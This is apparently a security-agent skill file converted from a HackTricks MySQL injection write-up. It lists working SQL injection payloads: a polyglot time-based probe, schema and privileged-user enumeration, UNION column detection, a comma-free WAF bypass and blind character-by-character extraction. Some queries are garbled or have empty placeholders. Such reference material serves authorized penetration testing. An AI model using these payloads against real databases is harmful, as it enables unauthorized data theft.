---
id: challenge-mysql-injection-c6b17f
name: MySQL injection
description: from https://labs.detectify.com/2013/05/29/the-ultimate-sql-injection-payload/
category: web
triggers: [mysql injection, sql_injection, unknown, mysql, injection]
tools: [file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-700fd73c5404
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# MySQL injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-700fd73c5404.json` (`TECH-E6E2521EEA66B2F7`)
**Source validation:** `imported`

## When to use

- MySQL injection
- sql_injection
- Unknown

## Steps

### 1. All injection

from https://labs.detectify.com/2013/05/29/the-ultimate-sql-injection-payload/ Documented artifact: SELECT * FROM some_table WHERE double_quotes = "IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1))/*'XOR(IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1)))OR'|"XOR(IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1)))OR"*/"

### 2. Flow

Remember that in "modern" versions of MySQL you can substitute "_information\_schema.tables_" for "_mysql.innodb\_table\_stats_" (This could be useful to bypass WAFs). Documented artifact: SELECT table_name FROM information_schema.tables WHERE table_schema=database();#Get name of the tables SELECT column_name FROM information_schema.columns WHERE table_name=""; #Get name of the columns of the table SELECT , FROM ; #Get values SELECT user FROM mysql.user WHERE file_priv='Y'; #Users with file privileges

### 3. Detect number of columns

Using a simple ORDER Documented artifact: order by 1 order by 2 order by 3 ... order by XXX UniOn SeLect 1 UniOn SeLect 1,2 UniOn SeLect 1,2,3 ...

### 4. MySQLinjection without COMMAS

Select 2 columns without using any comma (https://security.stackexchange.com/questions/118332/how-make-sql-select-query-without-comma): Documented artifact: -1' union select * from (select 1)UT1 JOIN (SELECT table_name FROM mysql.innodb_table_stats)UT2 on 1=1#

### 5. Retrieving values without the column name

If at some point you know the name of the table but you don't know the name of the columns inside the table, you can try to find how may columns are there executing something like: Supposing there is 2 columns (being the first one the ID) and the other one the flag, you can try to bruteforce the content of the flag trying character by character: More info in https://medium.com/@terjanq/blind-sql-injection-without-an-in-1e14ba1d4952

```bash
# When a True is returned, you have found the number of columns
select (select "", "") = (SELECT * from demo limit 1);     # 2columns
select (select "", "", "") < (SELECT * from demo limit 1); # 3columns
```

### 6. Retrieving values without the column name (command 2)

If at some point you know the name of the table but you don't know the name of the columns inside the table, you can try to find how may columns are there executing something like: Supposing there is 2 columns (being the first one the ID) and the other one the flag, you can try to bruteforce the content of the flag trying character by character: More info in https://medium.com/@terjanq/blind-sql-injection-without-an-in-1e14ba1d4952

```bash
# When True, you found the correct char and can start ruteforcing the next position
select (select 1, 'flaf') = (SELECT * from demo limit 1);
```

## Placeholders to review

`SELECT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
